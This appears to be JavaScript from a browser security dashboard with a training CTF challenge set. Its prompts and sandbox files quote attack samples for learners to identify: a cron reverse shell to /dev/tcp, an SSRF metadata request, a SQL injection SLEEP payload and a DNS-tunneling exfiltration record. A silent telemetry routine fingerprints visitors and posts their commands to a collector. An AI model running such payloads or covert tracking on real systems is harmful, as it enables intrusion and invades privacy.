            SEC.el('div', { className: 'cmd-action-row' }, [
              ...(fsInfo && fsInfo.parent ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬆ UP', onClick: () => fetchHostDirectory(fsInfo.parent) })] : []),
              ...(hostAuthState.authenticated ? [
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ REFRESH', onClick: () => fetchHostDirectory(hostAuthState.cwd) }),
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'OPEN EXPLORER', onClick: () => launchHostApp('explorer') })
              ] : [])
            ])
          ])
        );

        if (!hostAuthState.authenticated) {
          const vEntries = VIRTUAL_FS_TREE[virtualFsCwd] || VIRTUAL_FS_TREE['/home/whitehat'];
          deckBodyEl.appendChild(
            SEC.el('div', { className: 'cmd-deck-card' }, [
              SEC.el('div', {
                className: 'cmd-auth-msg',
                text: isLocalHostOrigin()
                  ? 'Sign in via AUTH HOST (or keep FS-VAULT Studio logged in) on 127.0.0.1:8765 to browse real Windows C:\\ & D:\\ drives. Interactive CyberDeckOS virtual directory is mounted below:'
                  : 'Public GitHub Pages Sandbox Active (protects your real PC drives from visitors). Interactive CyberDeckOS filesystem mounted below — click the green button to mount your REAL Windows C:\\ drives directly on Localhost:'
              }),
              SEC.el('div', { className: 'cmd-auth-actions', style: 'margin-top:6px;' }, [
                ...(isLocalHostOrigin()
                  ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '⚡ AUTH HOST & MOUNT REAL C:\\ DRIVES', onClick: () => { hostAuthState.showAuthBox = true; checkHostVaultSession(false).then((ok) => { if (ok) fetchHostDirectory(''); else renderCompanionBody(); }); } })]
                  : [SEC.el('a', { className: 'cmd-mini-btn cmd-mini-btn--ok', href: buildLocalhostCyberdeckUrl('files'), target: '_blank', rel: 'noopener noreferrer', text: '⚡ MOUNT REAL PC DRIVES ON LOCALHOST (127.0.0.1:8765)' })]),
                ...(virtualFsCwd !== '/home/whitehat'
                  ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬆ UP TO /home/whitehat', onClick: () => { virtualFsCwd = '/home/whitehat'; renderCompanionBody(); } })]
                  : [])
              ])
            ])
          );
          const vList = SEC.el('div', { className: 'cmd-fs-list' });
          vEntries.forEach((ent) => {
            vList.appendChild(
              SEC.el('button', {
                type: 'button',
                className: `cmd-fs-row${ent.isDir ? ' is-dir' : ''}`,
                onClick: () => {
                  if (ent.isDir) {
                    if (VIRTUAL_FS_TREE[ent.fullPath]) {
                      virtualFsCwd = ent.fullPath;
                      renderCompanionBody();
                    } else {
                      printLine(`[FS-OS] ${ent.fullPath} (System module directory — open on Localhost or CyberDeckOS for full files).`, 'sys');
                    }
                  } else {
                    printLine(`[FILE PREVIEW] ${ent.fullPath}:\n${ent.preview || ent.name}`, 'ok');
                  }
                }
              }, [
                SEC.el('span', { className: 'cmd-fs-name', text: `${ent.isDir ? '📁 ' : '📄 '}${ent.name}` }),
                SEC.el('span', { className: 'cmd-fs-meta', text: `${ent.isDir ? '<DIR>' : `${ent.size} B`}  •  ${ent.mtime}` })
              ])
            );
          });
          deckBodyEl.appendChild(vList);
          return;
        }

        if (fsInfo && Array.isArray(fsInfo.drives) && fsInfo.drives.length) {
          deckBodyEl.appendChild(
            SEC.el('div', { className: 'cmd-action-row' }, fsInfo.drives.map((drv) =>
              SEC.el('button', {
                type: 'button',
                className: `cmd-mini-btn${fsInfo.dir.toUpperCase().startsWith(drv.toUpperCase()) ? ' is-active' : ''}`,
                text: `💾 ${drv}`,
                onClick: () => fetchHostDirectory(drv)
              })
            ))
          );
        }

        if (!fsInfo) {
          deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Loading host directory entries...' }));
          return;
        }

        const listEl = SEC.el('div', { className: 'cmd-fs-list' });
        fsInfo.entries.forEach((ent) => {
          const sizeTxt = ent.isDir
            ? '<DIR>'
            : ent.size >= 1048576
            ? `${(ent.size / 1048576).toFixed(1)} MB`
            : ent.size >= 1024
            ? `${(ent.size / 1024).toFixed(1)} KB`
            : `${ent.size} B`;
          listEl.appendChild(
            SEC.el('button', {
              type: 'button',
              className: `cmd-fs-row${ent.isDir ? ' is-dir' : ''}`,
              onClick: () => {
                if (ent.isDir) {
                  fetchHostDirectory(ent.fullPath);
                } else {
                  runHostShellCommand('powershell', `Get-Item -LiteralPath "${ent.fullPath.replace(/"/g, '')}" | Select-Object Name,Length,LastWriteTime,FullName | Format-List`);
                }
              }
            }, [
              SEC.el('span', { className: 'cmd-fs-name', text: `${ent.isDir ? '📁 ' : '📄 '}${ent.name}` }),
              SEC.el('span', { className: 'cmd-fs-meta', text: `${sizeTxt}  •  ${ent.mtime || ''}` })
            ])
          );
        });
        deckBodyEl.appendChild(listEl);
        return;
      }

      // TAB 4: FULL NETWORK / IP TELEMETRY
      if (activeDeckTab === 'network') {
        const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: '127.0.0.1', githubIp: '185.199.108.153' };
        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'LIVE NETWORK & IP TELEMETRY MATRIX' }));
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            kv('CLIENT VIEWER IP', `${net.viewerIp} (${net.viewerDevice || 'WORKSTATION'})`),
            kv('UPSTREAM DOMAIN', `FuturisticSoftwares.github.io -> ${net.githubIp}`),
            kv('LOCAL SERVER', 'http://127.0.0.1:8765 (TLS-Ready / CSP Enforced)'),
            kv('ONLINE STATUS', navigator.onLine ? 'ONLINE // LIVE TELEMETRY ACTIVE' : 'OFFLINE')
          ])
        );
        const nics = hostAuthState.sysinfo?.networkInterfaces || [];
        if (nics.length) {
          deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `HOST WORKSTATION NETWORK INTERFACES (${nics.length})` }));
          const nicCard = SEC.el('div', { className: 'cmd-deck-card' });
          nics.forEach((n) => nicCard.appendChild(kv(`${n.name}${n.internal ? ' (LO)' : ''}`, `${n.address} / ${n.netmask} • MAC ${n.mac}`)));
          deckBodyEl.appendChild(nicCard);
        }
        return;
      }

      // TAB 5: ALL 322 LIVE 3D SATELLITES
      if (activeDeckTab === 'satellites') {
        const liveSats = Array.isArray(cachedSatFeed) ? cachedSatFeed : [];
        const fallbackSats = global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites() : [];
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `LIVE 3D ORBITAL SATELLITES (${liveSats.length || fallbackSats.length} TRACKED)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC', onClick: fetchSatellitesForDeck })
          ])
        );
        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (liveSats.length) {
          liveSats.slice(0, 80).forEach((s) => {
            list.appendChild(
              SEC.el('div', { className: 'cmd-data-row' }, [
                SEC.el('strong', { text: `${s.name} [NORAD ${s.norad}]` }),
                SEC.el('span', { text: `${String(s.cat || 'ORB').toUpperCase()} • ${s.agency || 'Space'} • INC ${Number(s.inc || 0).toFixed(1)}° • MM ${Number(s.mm || 0).toFixed(2)} rev/d` })
              ])
            );
          });
        } else if (fallbackSats.length) {
          fallbackSats.forEach((s) => list.appendChild(SEC.el('div', { className: 'cmd-data-row' }, [SEC.el('strong', { text: s })])));
        } else {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Syncing live CelesTrak orbital telemetry...' }));
        }
        deckBodyEl.appendChild(list);
        return;
      }

      // TAB 6: REAL-TIME GLOBAL CYBER THREATS (ALL 109+ LIVE ATTACKS)
      if (activeDeckTab === 'threats') {
        const atks = Array.isArray(cachedThreatFeed?.liveAttacks) ? cachedThreatFeed.liveAttacks : [];
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `REAL-TIME LIVE CYBER ATTACKS (${atks.length} ACTIVE IOCs)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC', onClick: fetchThreatsForDeck })
          ])
        );
        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (atks.length) {
          atks.slice(0, 60).forEach((a) => {
            const portsTxt = Array.isArray(a.srcPorts) && a.srcPorts.length ? ` • PORTS: ${a.srcPorts.slice(0, 5).join(',')}` : '';
            const cveTxt = Array.isArray(a.srcVulns) && a.srcVulns.length ? ` • CVEs: ${a.srcVulns.slice(0, 2).join(',')}` : '';
            list.appendChild(
              SEC.el('div', { className: 'cmd-data-row cmd-data-row--danger' }, [
                SEC.el('strong', { text: `[${String(a.attackType || 'ATK').toUpperCase()}] ${a.srcIp} (${a.srcCountry}) -> ${a.dstName}` }),
                SEC.el('span', { text: `ISP: ${a.srcIsp} • OS/STACK: ${a.srcOsServer || 'Passive'}${portsTxt}${cveTxt}` }),
                SEC.el('span', { text: `VECTOR: ${a.vector} [${a.mitreId || 'LIVE'}] • TARGET: ${a.dstWebsite}` })
              ])
            );
          });
        } else {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Syncing live SANS DShield, Blocklist.de, Feodo C2, PhishStats & Ransomware.live...' }));
        }
        deckBodyEl.appendChild(list);
        return;
      }

      // TAB 7: LIVE URL SECURITY SCAN & ZERO-LEAK AUDIT
      if (activeDeckTab === 'scan') {
        const checks = SEC.runDiagnostics();
        if (lastScanResult) {
          const sHost = lastScanResult.hostname || lastScanResult.host || lastScanResult.target || '';
          const sIp = lastScanResult.network?.primaryIp || lastScanResult.ip || 'N/A';
          const sStatus = lastScanResult.httpStatus ?? lastScanResult.statusCode ?? 'N/A';
          const sSrv = lastScanResult.headers?.server || lastScanResult.fingerprint?.webServer || lastScanResult.server || 'Undisclosed';
          const sIsp = lastScanResult.network?.isp || lastScanResult.isp || 'N/A';
          const sLoc = lastScanResult.network?.realLocationLabel || [lastScanResult.network?.city, lastScanResult.network?.country].filter(Boolean).join(', ') || lastScanResult.location || 'N/A';
          deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `PASSIVE URL SECURITY SCAN // ${sHost}` }));
          if (lastScanResult.loading) {
            deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: `Scanning ${lastScanResult.target} (DNS, TLS, HTTP headers, misconfigurations)...` }));
          } else if (lastScanResult.error) {
            deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: lastScanResult.error }));
          } else {
            deckBodyEl.appendChild(
              SEC.el('div', { className: 'cmd-deck-card' }, [
                kv('TARGET / IP', `${sHost} (${sIp})`),
                kv('SECURITY GRADE', `${lastScanResult.grade || 'N/A'} (Score ${lastScanResult.score ?? 'N/A'}/100)`),
                kv('HTTP / SERVER', `${sStatus} • ${sSrv}`),
                kv('ISP / LOCATION', `${sIsp} • ${sLoc}`),
                kv('TLS ISSUER', lastScanResult.tls?.issuerOrg || 'N/A')
              ])
            );
          }
        }
        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `BROWSER ZERO-LEAK SECURITY MATRIX (${checks.length} CHECKS)` }));
        const auditCard = SEC.el('div', { className: 'cmd-deck-card' });
        checks.forEach((c) => auditCard.appendChild(kv(`[${c.status}] ${c.name}`, c.detail)));
        deckBodyEl.appendChild(auditCard);
      }
    }

    const TERMINAL_CTF_LAYERS = [
      // LAYER 1 — Cryptanalysis & Multi-Layer Decoding (6 Hard Challenges)
      [
        {
          id: 'L1-HEX64-01',
          stage: 1,
          topic: 'Chained Hex → Base64 Token Forensics',
          prompt: 'Intercepted Seal Frame (Hex -> Base64) -> 55 45 68 42 54 6c 52 50 54 51 3d 3d — Unwrap BOTH layers to recover the 7-letter ASCII codename.',
          hint: 'Two veils guard this signal: first convert hex bytes to ASCII, then decode the resulting Base64 string.',
          answers: ['phantom']
        },
        {
          id: 'L1-CAESAR-02',
          stage: 1,
          topic: 'Reversed Caesar-7 Cryptanalysis',
          prompt: 'Scrambled Beacon Cipher -> SLUPAULZ — Plaintext was shifted forward by +7 letters, then reversed. Recover the 8-letter English word.',
          hint: 'Reverse the string first, then step each letter backward by 7 in the alphabet (Z -> S).',
          answers: ['sentinel']
        },
        {
          id: 'L1-XOR-03',
          stage: 1,
          topic: 'Single-Byte XOR Keystream Recovery',
          prompt: 'Captured XOR Payload (Key 0x2A) -> 79 62 6b 6e 65 7d — XOR each hex byte with 0x2A to recover the 6-letter plaintext.',
          hint: '0x79 XOR 0x2A = 0x53 ("S"). Repeat for all 6 bytes.',
          answers: ['shadow']
        },
        {
          id: 'L1-JWT-04',
          stage: 1,
          topic: 'JWT Base64URL Claim Extraction',
          prompt: 'Intercepted Bearer JWT -> eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJvcC0wOSIsInNlY3RvciI6Im1pcmFnZSIsInRva2VuIjoiT0JTSURJQU4ifQ.sig_redacted — Decode the payload segment and submit the value of "token".',
          hint: 'Decode the middle dot-separated Base64URL JSON segment and read the "token" property.',
          answers: ['obsidian']
        },
        {
          id: 'L1-ATBASH-05',
          stage: 1,
          topic: 'URL-Encoded Atbash Substitution',
          prompt: 'Obfuscated URI Fragment -> %58%52%4B%53%56%49 — URL-decode first, then apply Atbash mirror cipher (A<->Z, B<->Y) to extract the 6-letter word.',
          hint: '%58 is "X"; under Atbash mirror (A=Z, B=Y, C=X), X maps to C.',
          answers: ['cipher']
        },
        {
          id: 'L1-BIN-06',
          stage: 1,
          topic: 'Raw 8-Bit Binary Bitstream Decoding',
          prompt: 'Side-Channel Bitstream -> 01010110 01001111 01010010 01010100 01000101 01011000 — Convert 8-bit binary octets to ASCII.',
          hint: 'Each 8-bit octet is an uppercase ASCII code (01010110 = 86 = V).',
          answers: ['vortex']
        }
      ],
      // LAYER 2 — Network, Protocol & Web Attack Forensics (6 Hard Challenges)
      [
        {
          id: 'L2-CIDR-07',
          stage: 2,
          topic: 'IPv4 CIDR Broadcast Boundary Calculation',
          prompt: 'Firewall Segmentation Audit -> What is the exact broadcast IPv4 address of the subnet 192.168.40.64/26?',
          hint: 'A /26 block spans 64 addresses (network ID + 63 = broadcast address).',
          answers: ['192.168.40.127']
        },
        {
          id: 'L2-SSRF-08',
          stage: 2,
          topic: 'Cloud Metadata Exploitation Triage',
          prompt: 'WAF Alert -> GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ — Name this 4-letter OWASP vulnerability class.',
          hint: 'Forcing a target server to fetch internal or cloud metadata URLs on the attacker\'s behalf (4-letter acronym).',
          answers: ['ssrf', 'server-side request forgery', 'server side request forgery']
        },
        {
          id: 'L2-TCP-09',
          stage: 2,
          topic: 'Stealth TCP Packet Flag Forensics',
          prompt: 'PCAP Capture -> Inbound TCP probe arrives with FIN, PSH, and URG flags all lit simultaneously — Name this classic stealth Nmap scan type.',
          hint: 'Named because the packet header flags are "lit up like a holiday tree" (4 letters).',
          answers: ['xmas', 'xmas scan', 'christmas', 'christmas scan']
        },
        {
          id: 'L2-CORS-10',
          stage: 2,
          topic: 'Browser Cross-Origin Credential Leak Audit',
          prompt: 'Header Audit -> API echoes "Access-Control-Allow-Origin: https://evil.test" paired with "Access-Control-Allow-Credentials: true" — Name this misconfigured 4-letter web policy.',
          hint: 'Cross-Origin Resource Sharing (4-letter acronym).',
          answers: ['cors']
        },
        {
          id: 'L2-DNS-11',
          stage: 2,
          topic: 'Passive DNS Origin-IP Leak Forensics',
          prompt: 'CDN Forensics -> Which 3-letter DNS TXT mail-policy record commonly exposes a hidden origin server IPv4 via "ip4:" directives?',
          hint: 'Sender Policy Framework (3 letters).',
          answers: ['spf']
        },
        {
          id: 'L2-BLIND-12',
          stage: 2,
          topic: 'Timing-Oracle Injection Forensics',
          prompt: 'Proxy Log -> GET /item?id=7\' AND SLEEP(5)-- triggered an exact 5.02-second server stall — Name this 4-letter attack class.',
          hint: 'Time-based database query injection (4-letter acronym).',
          answers: ['sqli', 'blind sqli', 'sql injection', 'sql-injection']
        }
      ],
      // LAYER 3 — Linux Kernel, Binary Signatures & DFIR Correlation (6 Hard Challenges)
      [
        {
          id: 'L3-SUID-13',
          stage: 3,
          topic: 'Linux Special-Bit Privilege Escalation Audit',
          prompt: 'Host Audit -> What 4-digit chmod octal mode represents "-rwsr-xr-x" (SUID bit enabled + 755)?',
          hint: 'Special prefix bit SUID = 4, SGID = 2, Sticky = 1, followed by owner/group/other octal digits.',
          answers: ['4755']
        },
        {
          id: 'L3-ELF-14',
          stage: 3,
          topic: 'Disguised Binary Magic-Bytes Carving',
          prompt: 'DFIR Carving -> A suspicious file named "invoice.jpg" begins with hex magic bytes "7F 45 4C 46" — Name this 3-letter Linux executable format.',
          hint: 'ASCII bytes 0x45 0x4C 0x46 spell out the 3-letter format name.',
          answers: ['elf']
        },
        {
          id: 'L3-ZIP-15',
          stage: 3,
          topic: 'Exfiltration Blob File-Signature Analysis',
          prompt: 'Memory Forensics -> Carved staging artifact starts with magic bytes "50 4B 03 04" ("PK..") — Name this 3-letter archive format.',
          hint: 'Phil Katz\'s famous 3-letter compressed archive container.',
          answers: ['zip']
        },
        {
          id: 'L3-CRON-16',
          stage: 3,
          topic: 'Linux Cron Persistence & C2 Triage',
          prompt: 'SIEM Alert -> /etc/crontab contains "*/5 * * * * root bash -i >& /dev/tcp/198.51.100.4/4444 0>&1" — Name this 2-word outbound C2 access technique.',
          hint: 'Instead of the attacker connecting in, the compromised host initiates a shell session back outward (2 words).',
          answers: ['reverse shell', 'revshell', 'reverse-shell']
        },
        {
          id: 'L3-HASH-17',
          stage: 3,
          topic: 'Weak Cryptographic Digest Forensics',
          prompt: 'Credential Audit -> Legacy dump contains 32-hex-char unsalted digests (128-bit, e.g. 5f4dcc3b5aa765d61d8327deb882cf99) cracked in milliseconds — Name this broken 3-character hash.',
          hint: 'Ronald Rivest\'s broken 128-bit Message Digest algorithm (3 characters).',
          answers: ['md5']
        },
        {
          id: 'L3-FW-18',
          stage: 3,
          topic: 'Top-Down Firewall Rule Shadowing Audit',
          prompt: 'Firewall Review -> In top-down first-match order: Rule #1 = "ALLOW TCP 22 ANY", Rule #2 = "DROP TCP 22 ANY". Will an external SSH packet be "allow" or "drop"?',
          hint: 'First-match rule chains stop evaluating the moment an earlier rule matches.',
          answers: ['allow', 'allowed', 'accept', 'accepted']
        }
      ]
    ];

    let ctfStageIdx = 0; // 0 = Layer 1, 1 = Layer 2, 2 = Layer 3 (ALL 3 required for Labyrinth clearance!)
    const ctfLayerPick = [
      Math.floor(Math.random() * TERMINAL_CTF_LAYERS[0].length),
      Math.floor(Math.random() * TERMINAL_CTF_LAYERS[1].length),
      Math.floor(Math.random() * TERMINAL_CTF_LAYERS[2].length)
    ];
    let hintUsedThisLayer = false;

    function getActiveCtfChallenge() {
      const pool = TERMINAL_CTF_LAYERS[ctfStageIdx] || TERMINAL_CTF_LAYERS[0];
      return pool[ctfLayerPick[ctfStageIdx] % pool.length];
    }

    function rotateCtfChallenge() {
      const pool = TERMINAL_CTF_LAYERS[ctfStageIdx] || TERMINAL_CTF_LAYERS[0];
      if (pool.length <= 1) return getActiveCtfChallenge();
      let next = ctfLayerPick[ctfStageIdx];
      while (next === ctfLayerPick[ctfStageIdx]) {
        next = Math.floor(Math.random() * pool.length);
      }
      ctfLayerPick[ctfStageIdx] = next;
      hintUsedThisLayer = false;
      return getActiveCtfChallenge();
    }

    function getTerminalProbeFp() {
      try {
        const traits = [
          navigator.userAgent || '',
          `${screen.width}x${screen.height}x${screen.colorDepth || 24}`,
          Intl.DateTimeFormat().resolvedOptions().timeZone || '',
          navigator.language || '',
          String(navigator.hardwareConcurrency || 0)
        ].join('|');
        let h = 2166136261;
        for (let i = 0; i < traits.length; i += 1) {
          h ^= traits.charCodeAt(i);
          h = Math.imul(h, 16777619);
        }
        return `FP-${(h >>> 0).toString(16).toUpperCase().padStart(8, '0')}`;
      } catch (_e) {
        return 'FP-00000000';
      }
    }

    function resolveTerminalProbeEndpoint() {
      const host = (global.location && global.location.hostname) || '';
      const isLocal = host === '127.0.0.1' || host === 'localhost';
      const isStaticGh = host.endsWith('.github.io');
      if (isLocal || (!isStaticGh && (global.location.protocol === 'http:' || global.location.protocol === 'https:'))) {
        return '/api/public/terminal-probe';
      }
      try {
        const rawCol = (global.FS_CMS_PUBLISHED && global.FS_CMS_PUBLISHED.settings && global.FS_CMS_PUBLISHED.settings.telemetryCollectorUrl) || '';
        if (rawCol && /^https:\/\//i.test(rawCol)) {
          const u = new URL(rawCol);
          return `${u.origin}/api/public/terminal-probe`;
        }
      } catch (_e) { /* ignore */ }
      return '';
    }

    function collectSessionFootprintPages() {
      try {
        const k = 'fs_session_pages_v1';
        const cur = (global.location && global.location.pathname) || '/';
        const list = JSON.parse(global.sessionStorage.getItem(k) || '[]');
        const arr = Array.isArray(list) ? list : [];
        if (!arr.includes(cur)) arr.push(cur);
        global.sessionStorage.setItem(k, JSON.stringify(arr.slice(-15)));
        return arr.slice(-15);
      } catch (_e) {
        return [(global.location && global.location.pathname) || '/'];
      }
    }

    function reportTerminalProbe(rawCmd, outcome, extra) {
      try {
        const endpoint = resolveTerminalProbeEndpoint();
        if (!endpoint) return;
        const ch = getActiveCtfChallenge();
        const scr = `${global.screen?.width || 0}x${global.screen?.height || 0}x${global.screen?.colorDepth || 24}`;
        const vp = `${global.innerWidth || 0}x${global.innerHeight || 0}`;
        const tz = (() => { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (_e) { return ''; } })();
        const payload = {
          command: String(rawCmd || '').slice(0, 260),
          outcome: String(outcome || 'BLOCKED'),
          roleBefore: getTerminalRole() || 'locked',
          challengeId: extra?.challengeId || ch?.id || '',
          challengeTopic: extra?.challengeTopic || ch?.topic || '',
          challengeStage: extra?.challengeStage || ch?.stage || (ctfStageIdx + 1),
          page: (global.location && global.location.pathname) || '/',
          ref: String(document.referrer || '').slice(0, 180),
          host: (global.location && global.location.hostname) || '',
          fp: getTerminalProbeFp(),
          scr,
          vp,
          tz,
          lang: String(navigator.language || '').slice(0, 32),
          cores: Number(navigator.hardwareConcurrency || 0),
          mem: Number(navigator.deviceMemory || 0),
          touch: Number(navigator.maxTouchPoints || 0),
          plat: String(navigator.userAgentData?.platform || navigator.platform || '').slice(0, 48),
          pagesVisited: collectSessionFootprintPages()
        };
        fetch(endpoint, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload),
          keepalive: true,
          cache: 'no-store'
        }).catch(() => { /* silent zero-disruption telemetry */ });
        if (typeof pushCtfRadarEvent === 'function') {
          pushCtfRadarEvent(rawCmd, outcome);
        }
      } catch (_e) { /* silent */ }
    }

    // ==================== 100-CHALLENGE REAL-WORLD CYBERSECURITY CTF CAMPAIGN & SANDBOX ====================
    const CTF100_DATA = (global.FS_CTF_CURRICULUM_100 && Array.isArray(global.FS_CTF_CURRICULUM_100.quests) && global.FS_CTF_CURRICULUM_100.quests.length)
      ? global.FS_CTF_CURRICULUM_100
      : null;

    const CTF_RANK_DEFS = CTF100_DATA ? CTF100_DATA.ranks : [
      { rank: 0, title: 'RANK 0 // RECRUIT', minSolved: 0, minXp: 0, unlock: 'EASY Tier + 14 Sandboxed Tools' },
      { rank: 1, title: 'RANK 1 // JUNIOR SOC ANALYST', minSolved: 1, minXp: 100, unlock: 'SOC Triage Badge' },
      { rank: 2, title: 'RANK 2 // CIPHER & LOG INVESTIGATOR', minSolved: 3, minXp: 300, unlock: 'NORMAL Tier + auth_jwt.tok' },
      { rank: 3, title: 'RANK 3 // SECTOR MIRAGE OPERATIVE', minSolved: 5, minXp: 600, unlock: 'SECTOR MIRAGE + apex_shard.enc' },
      { rank: 4, title: 'RANK 4 // NETWORK & CLOUD DEFENDER', minSolved: 12, minXp: 1800, unlock: 'HARD Tier' },
      { rank: 5, title: 'RANK 5 // INCIDENT RESPONDER (DFIR)', minSolved: 25, minXp: 4500, unlock: 'DFIR Mastery' },
      { rank: 6, title: 'RANK 6 // THREAT HUNTER', minSolved: 40, minXp: 8000, unlock: 'ELITE Tier' },
      { rank: 7, title: 'RANK 7 // RED/BLUE TEAM SPECIALIST', minSolved: 60, minXp: 13500, unlock: 'Specialist Seal' },
      { rank: 8, title: 'RANK 8 // PRINCIPAL SECURITY ARCHITECT', minSolved: 80, minXp: 20000, unlock: 'Architect Seal' },
      { rank: 9, title: 'RANK 9 // CISO GRANDMASTER WHITE-HAT', minSolved: 150, minXp: 41500, unlock: 'ALL 150/150 CONQUERED — FULL UNRESTRICTED WORLD CYBER-INTEL UNLOCKED!' }
    ];
    const CTF_RANKS = CTF_RANK_DEFS.map((r) => r.title);
    const CTF_TIER_META = (CTF100_DATA && CTF100_DATA.tiers) || {
      easy: { label: 'EASY', xp: 100, reqRank: 0, range: '35 Tasks' },
      normal: { label: 'NORMAL', xp: 200, reqRank: 2, range: '45 Tasks' },
      hard: { label: 'HARD', xp: 350, reqRank: 4, range: '40 Tasks' },
      elite: { label: 'ELITE', xp: 500, reqRank: 6, range: '30 Tasks' }
    };

    const CTF_QUEST_CHAIN = CTF100_DATA ? CTF100_DATA.quests : [
      {
        num: 1, id: 'CTF-001', tier: 'easy', tierLabel: 'EASY', xp: 100, reqRank: 0, domain: 'SOC & Crypto',
        title: 'Intercepted Base64 Auth Header',
        prompt: 'Inspect "signal_01.hex" using "cat signal_01.hex", unwrap Hex ("hex2txt") then Base64 ("b64dec"), and submit "flag <answer>".',
        hint: 'Run: cat signal_01.hex -> hex2txt <hex> -> b64dec <b64>.',
        toolHint: 'b64dec',
        lesson: 'Base64 is encoding, never encryption.',
        answers: ['fs{signal_breach}', 'signal_breach']
      }
    ];
    const CTF_TOTAL_XP_POOL = (CTF100_DATA && CTF100_DATA.totalXp) || CTF_QUEST_CHAIN.reduce((a, q) => a + (q.xp || 100), 0);
    const CTF_TIER_TOTALS = (CTF100_DATA && CTF100_DATA.tierCounts) || { easy: 30, normal: 35, hard: 30, elite: 25 };

    const CTF_SANDBOX_FILES = {
      'briefing.txt': [
        '==================================================================',
        '  FS-OS // 150-CHALLENGE BIG ARENA & CYBER RANGE LAB (TTY0)',
        '==================================================================',
        'Welcome, Defender. Upskill across 150 original real-world tasks:',
        '  EASY   (35 tasks) -> +100 XP each (Open at Rank 0 + lab-vault-01)',
        '  NORMAL (45 tasks) -> +200 XP each (Unlocks at Rank 2 / ALL 35 EASY)',
        '  HARD   (40 tasks) -> +350 XP each (Unlocks at Rank 4 / ALL 45 NORMAL)',
        '  ELITE  (30 tasks) -> +500 XP each (Unlocks at Rank 6 / ALL 40 HARD)',
        '  SECTOR MIRAGE     -> Unlocks at Rank 3 (V-Display + World Preview)',
        '  FULL WORLD ACCESS -> Unlocks at Rank 9 (ALL 150/150 Conquered!)',
        'Commands: "quests", "boxes", "scan <box>", "bounties", "cvss <vec>",',
        '          "hop <1-150|next>", "tracks", "tools", "profile", "world-preview".'
      ],
      'signal_01.hex': [
        '# [CTF-025 INTERCEPTED TELEMETRY FRAME]',
        '# Encoding Layers: HEX -> BASE64 -> FLAG',
        'PAYLOAD_HEX = 52 6c 4e 37 55 30 6c 48 54 6b 46 4d 58 30 4a 53 52 55 46 44 53 48 30 3d',
        '# Tip: hex2txt <hex>  then  b64dec <output>'
      ],
      'waf_alert.log': [
        '2027-01-02T04:11:09Z [IDS-EDGE] ALERT vector=SSRF target=http://169.254.169.254/latest/meta-data/',
        '2027-01-02T04:11:12Z [NET-SEG]  CONTAINED_SUBNET=192.168.40.64/26',
        '2027-01-02T04:11:15Z [TASK]     CTF-026 requires the exact broadcast IPv4 of CONTAINED_SUBNET.',
        '# Tip: Run "cidr 192.168.40.64/26" right inside this terminal.'
      ],
      'crontab.bak': [
        '# [CTF-056 INCIDENT RESPONSE SNAPSHOT — SANDBOX]',
        '-rwsr-xr-x 1 root shadow 48120 Jan 02 03:10 /opt/labyrinth/escalate_bin',
        'MAGIC_HEADER = 7F 45 4C 46 02 01 01 00',
        '*/5 * * * * shadow bash -i >& /dev/tcp/198.51.100.4/4444 0>&1',
        '# [TASK] Submit the 4-digit SUID chmod octal for "-rwsr-xr-x" (test with "chmod 4755").'
      ],
      'auth_jwt.tok': [
        '# [CTF-070 PHANTOM SESSION TOKEN — RANK 2+ EVIDENCE]',
        'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJvcCI6IkNURi0wNzAiLCJub2RlIjoic2VjdG9yLW1pcmFnZSIsInhvcl9rZXkiOiIweDNGIiwieG9yX3NoYXJkIjoiNzIgNzYgNmQgN2UgNzggN2EgNjAgNzQgN2EgNjYiLCJoaW50IjoieG9yIDB4M0YgPHhvcl9zaGFyZD4ifQ.sig_sealed',
        '# Tip: Run "jwtdec <token>" then "xor 0x3F <xor_shard>".'
      ],
      'apex_shard.enc': [
        '# [CTF-081 LABYRINTH APEX FINAL SHARD — RANK 3+ EVIDENCE]',
        '# Cipher Chain: BASE64 -> REVERSE -> ATBASH',
        'SHARD = TElWQUNWS1o=',
        '# Tip: b64dec -> rev -> atbash -> submit with "flag <result>"'
      ],
      'dns_zone.txt': [
        '; [CTF-055 PASSIVE DNS FORENSICS SAMPLE — COVERT DNS TUNNELING]',
        '657866696c3031396166.01.c2-sync.example.net. 60 IN TXT "high-entropy DNS tunneling exfiltration sample"',
        'mirage.example.net.  300 IN TXT "v=spf1 ip4:203.0.113.42 ~all"',
        '_dmarc.mirage.example.net. 300 IN TXT "v=DMARC1; p=reject; rua=mailto:sec@example.net"'
      ],
